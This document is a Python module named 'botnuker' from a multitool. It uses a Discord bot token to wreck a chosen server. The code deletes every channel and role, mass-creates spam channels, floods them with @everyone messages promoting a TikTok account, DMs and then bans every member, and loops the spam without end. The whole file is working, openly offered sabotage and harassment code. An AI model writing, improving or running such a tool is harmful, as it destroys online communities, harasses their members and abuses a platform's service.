# modules/botnuker.py — Ethicalkxm Multitool v4
# pip install pystyle requests

import os
import time
import base64
import requests
import threading
import json
from concurrent.futures import ThreadPoolExecutor
from pystyle import Colorate, Colors

COLOR = Colors.orange
lock = threading.Lock()

CONFIG_FILE = os.path.join(os.path.dirname(os.path.dirname(__file__)), "config.json")

def get_config():
    defaults = {
        "BOT_NAME": "ETHICALKXM",
        "BOT_AVATAR_URL": "https://i.imgur.com/syybvQc.jpeg",
        "SPAM_TEXT": "@everyone ETHICALKXM WAS HERE — {link}",
        "SPAM_LINK": "https://www.tiktok.com/@ethicalkxm",
        "SPAM_IMAGE_URL": "https://i.ibb.co/7t0JxPNg/Untitled.png",
        "DM_TEXT": "ETHICALKXM WAS HERE. {link}"
    }
    if os.path.exists(CONFIG_FILE):
        try:
            with open(CONFIG_FILE, 'r') as f:
                return json.load(f)
        except:
            pass
    return defaults

# ── LIMITY ───────────────────────────────────────────────────────────
CATEGORY_COUNT      = 50
CHANNELS_PER_CAT    = 50
MAX_CHANNELS_TOTAL  = 500

WORKERS_DELETE = 15
WORKERS_CREATE = 8
WORKERS_SPAM   = 8
WORKERS_BAN    = 15
WORKERS_DM     = 3 # Niższy wątek dla DM, żeby nie złapać natychmiastowego bana

ascii_banner = r"""
__                                          
                      / /___  ______ ___                           
                     / //_/ |/_/ __ `__ \                          
                    / ,< _>  </ / / / / /                          
       ___         /_/|_/_/|_/_/ /_/_/_/             __            
  ____/ (_)_____________  _________/ /  ____  __  __/ /_____  _____
 / __  / / ___/ ___/ __ \/ ___/ __  /  / __ \/ / / / //_/ _ \/ ___/
/ /_/ / (__  ) /__/ /_/ / /  / /_/ /  / / / / /_/ / ,< /  __/ /    
\__,_/_/____/\___/\____/_/   \__,_/  /_/ /_/\__,_/_/|_|\___/_/     
"""

def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

def pause():
    input(Colorate.Color(COLOR, "\n [enter] back to menu..."))

def api(method, endpoint, token, json_data=None, files=None, data=None):
    url = f"https://discord.com/api/v9/{endpoint}"
    headers = {"Authorization": f"Bot {token}"}
    if not files and not data:
        headers["Content-Type"] = "application/json"
    
    for _ in range(5):
        try:
            r = requests.request(method, url, headers=headers,
                                 json=json_data, files=files, data=data, timeout=20)
            if r.status_code == 429:
                time.sleep(float(r.json().get("retry_after", 2.0)) + 0.5)
                continue
            if r.status_code in (200, 201, 204):
                return r.json() if r.text else {}
            
            if r.status_code in (401, 403):
                print(Colorate.Color(Colors.red, f"\n\n [!] ERROR {r.status_code}: {r.text}"))
                time.sleep(1)
            return None
        except Exception:
            time.sleep(1)
    return None

def fetch_image_bytes(url):
    try:
        return requests.get(url, timeout=15).content
    except Exception:
        return None

def change_profile(token, name, avatar_url):
    print(Colorate.Color(COLOR, " [*] changing bot name and avatar..."))
    img = fetch_image_bytes(avatar_url)
    avatar_uri = None
    if img:
        b64 = base64.b64encode(img).decode('utf-8')
        avatar_uri = f"data:image/png;base64,{b64}"
    payload = {"username": name}
    if avatar_uri:
        payload["avatar"] = avatar_uri
    res = api("PATCH", "users/@me", token, json_data=payload)
    print(Colorate.Color(COLOR, f" [+] profile: {name}" if res else " [!] profile fail"))

def get_guilds(token):
    return api("GET", "users/@me/guilds", token) or []

def get_channels(token, guild_id):
    return api("GET", f"guilds/{guild_id}/channels", token) or []

def delete_channel(token, channel_id):
    api("DELETE", f"channels/{channel_id}", token)
    with lock:
        print(Colorate.Color(COLOR, f" [-] deleted {channel_id}"), end="\r")

def delete_role(token, guild_id, role_id):
    api("DELETE", f"guilds/{guild_id}/roles/{role_id}", token)
    with lock:
        print(Colorate.Color(COLOR, f" [-] deleted role {role_id}"), end="\r")

def create_category(token, guild_id, index):
    res = api("POST", f"guilds/{guild_id}/channels", token, json_data={
        "name": f"KXM-CAT-{index}", "type": 4
    })
    if res:
        with lock:
            print(Colorate.Color(COLOR, f" [+] category {index}"), end="\r")
        return res.get("id")
    return None

def create_channel(token, guild_id, index, parent_id=None):
    payload = {"name": f"kxm-was-here-{index}", "type": 0}
    if parent_id:
        payload["parent_id"] = parent_id
    res = api("POST", f"guilds/{guild_id}/channels", token, json_data=payload)
    if res:
        with lock:
            print(Colorate.Color(COLOR, f" [+] channel {index}"), end="\r")
        return res.get("id")
    return None

def spam_channel(token, channel_id, img_bytes, text, link):
    content = text.replace("{link}", link)
    files = {'file': ('kxm.png', img_bytes, 'image/png')} if img_bytes else None
    data = {'content': content}
    api("POST", f"channels/{channel_id}/messages", token, data=data, files=files)
    with lock:
        print(Colorate.Color(COLOR, f" [*] spam {channel_id}"), end="\r")

def ban_member(token, guild_id, user_id):
    api("PUT", f"guilds/{guild_id}/bans/{user_id}", token)
    with lock:
        print(Colorate.Color(COLOR, f" [x] ban {user_id}"), end="\r")

# ── NOWA FUNKCJA: DM ─────────────────────────────────────────────────
def dm_member(token, user_id, text, link):
    # 1. Otwórz kanał DM
    res = api("POST", "users/@me/channels", token, json_data={"recipient_id": user_id})
    if res and "id" in res:
        dm_id = res["id"]
        # 2. Wyślij wiadomość
        content = text.replace("{link}", link)
        api("POST", f"channels/{dm_id}/messages", token, json_data={"content": content})
        with lock:
            print(Colorate.Color(COLOR, f" [>] dm {user_id}"), end="\r")

# ── GŁÓWNA LOGIKA ────────────────────────────────────────────────────
def nuke(token, guild_id, cfg):
    print(Colorate.Color(COLOR, "\n [*] gathering..."))
    img_bytes = fetch_image_bytes(cfg["SPAM_IMAGE_URL"])
    channels = get_channels(token, guild_id)
    members  = api("GET", f"guilds/{guild_id}/members?limit=1000", token) or []
    roles    = api("GET", f"guilds/{guild_id}/roles", token) or []

    print(Colorate.Color(COLOR, f" [*] deleting {len(channels)} channels..."))
    with ThreadPoolExecutor(max_workers=WORKERS_DELETE) as ex:
        list(ex.map(lambda ch: delete_channel(token, ch['id']), channels))
    print(Colorate.Color(COLOR, "\n [+] channels cleared."))

    roles_to_del = [r for r in roles if r['name'] != '@everyone' and not r.get('managed')]
    print(Colorate.Color(COLOR, f" [*] deleting {len(roles_to_del)} roles..."))
    with ThreadPoolExecutor(max_workers=WORKERS_DELETE) as ex:
        list(ex.map(lambda r: delete_role(token, guild_id, r['id']), roles_to_del))
    print(Colorate.Color(COLOR, "\n [+] roles cleared."))

    print(Colorate.Color(COLOR, f" [*] creating {CATEGORY_COUNT} categories..."))
    with ThreadPoolExecutor(max_workers=WORKERS_CREATE) as ex:
        cat_ids = list(ex.map(lambda i: create_category(token, guild_id, i), range(CATEGORY_COUNT)))
    cat_ids = [c for c in cat_ids if c]
    print(Colorate.Color(COLOR, f"\n [+] categories: {len(cat_ids)}"))

    print(Colorate.Color(COLOR, f" [*] creating channels under categories (up to limit)..."))
    created = 0
    idx = 0
    current_total = len(cat_ids)

    for cat_id in cat_ids:
        if current_total >= MAX_CHANNELS_TOTAL:
            break
        per_cat = min(CHANNELS_PER_CAT, MAX_CHANNELS_TOTAL - current_total)
        with ThreadPoolExecutor(max_workers=WORKERS_CREATE) as ex:
            new_ids = list(ex.map(
                lambda i: create_channel(token, guild_id, idx + i, cat_id),
                range(per_cat)
            ))
        created += len([c for c in new_ids if c])
        current_total += per_cat
        idx += per_cat
        if current_total >= MAX_CHANNELS_TOTAL:
            break

    print(Colorate.Color(COLOR, f"\n [+] channels: {created}"))

    all_channels = [ch for ch in get_channels(token, guild_id) if ch['type'] == 0]
    print(Colorate.Color(COLOR, f" [*] spamming {len(all_channels)} channels..."))
    with ThreadPoolExecutor(max_workers=WORKERS_SPAM) as ex:
        list(ex.map(lambda ch: spam_channel(token, ch['id'], img_bytes, cfg['SPAM_TEXT'], cfg['SPAM_LINK']), all_channels))
    print(Colorate.Color(COLOR, "\n [+] spam done."))

    # NOWY BLOK: Wysyłanie DM do członków
    print(Colorate.Color(COLOR, f" [*] sending DMs to {len(members)} members..."))
    dm_text = cfg.get("DM_TEXT", "ETHICALKXM WAS HERE. {link}")
    with ThreadPoolExecutor(max_workers=WORKERS_DM) as ex:
        list(ex.map(lambda m: dm_member(token, m['user']['id'], dm_text, cfg['SPAM_LINK']), members))
    print(Colorate.Color(COLOR, "\n [+] DMs done."))

    print(Colorate.Color(COLOR, f" [*] banning {len(members)} members..."))
    with ThreadPoolExecutor(max_workers=WORKERS_BAN) as ex:
        list(ex.map(lambda m: ban_member(token, guild_id, m['user']['id']), members))
    print(Colorate.Color(COLOR, "\n [+] bans done."))

    print(Colorate.Color(COLOR, " [*] spam loop... (Ctrl+C = back to menu)"))
    while True:
        try:
            chans = [ch for ch in get_channels(token, guild_id) if ch['type'] == 0]
            with ThreadPoolExecutor(max_workers=WORKERS_SPAM) as ex:
                list(ex.map(lambda ch: spam_channel(token, ch['id'], img_bytes, cfg['SPAM_TEXT'], cfg['SPAM_LINK']), chans))
        except KeyboardInterrupt:
            raise
        except Exception:
            time.sleep(2)

def run():
    clear()
    print(Colorate.Color(COLOR, ascii_banner))
    print(Colorate.Color(COLOR, "+-----------------------------------------------------------+\n"))

    token = input(Colorate.Color(COLOR, " bot token (-1 = back): ")).strip()
    if not token or token == "-1":
        return

    me = api("GET", "users/@me", token)
    if not me:
        print(Colorate.Color(COLOR, " [!] bad token."))
        pause()
        return

    cfg = get_config()
    print(Colorate.Color(COLOR, f" [+] logged in: {me.get('username')}"))
    change_profile(token, cfg["BOT_NAME"], cfg["BOT_AVATAR_URL"])
    time.sleep(1)

    guilds = get_guilds(token)
    if not guilds:
        print(Colorate.Color(COLOR, " [!] no servers."))
        pause()
        return

    for i, g in enumerate(guilds):
        print(Colorate.Color(COLOR, f" [{i}] {g['name']} (ID: {g['id']})"))

    try:
        idx = int(input(Colorate.Color(COLOR, "\n pick server (-1 = back): ")).strip())
        if idx == -1:
            return
        guild_id = guilds[idx]['id']
    except Exception:
        print(Colorate.Color(COLOR, " [!] bad pick."))
        pause()
        return

    if input(Colorate.Color(COLOR, " [!] REALLY? (y/n): ")).strip().lower() != "y":
        return

    try:
        nuke(token, guild_id, cfg)
    except KeyboardInterrupt:
        print(Colorate.Color(COLOR, "\n [!] interrupted — back to menu."))
    except Exception as e:
        print(Colorate.Color(COLOR, f"\n [!] error: {e} — back to menu."))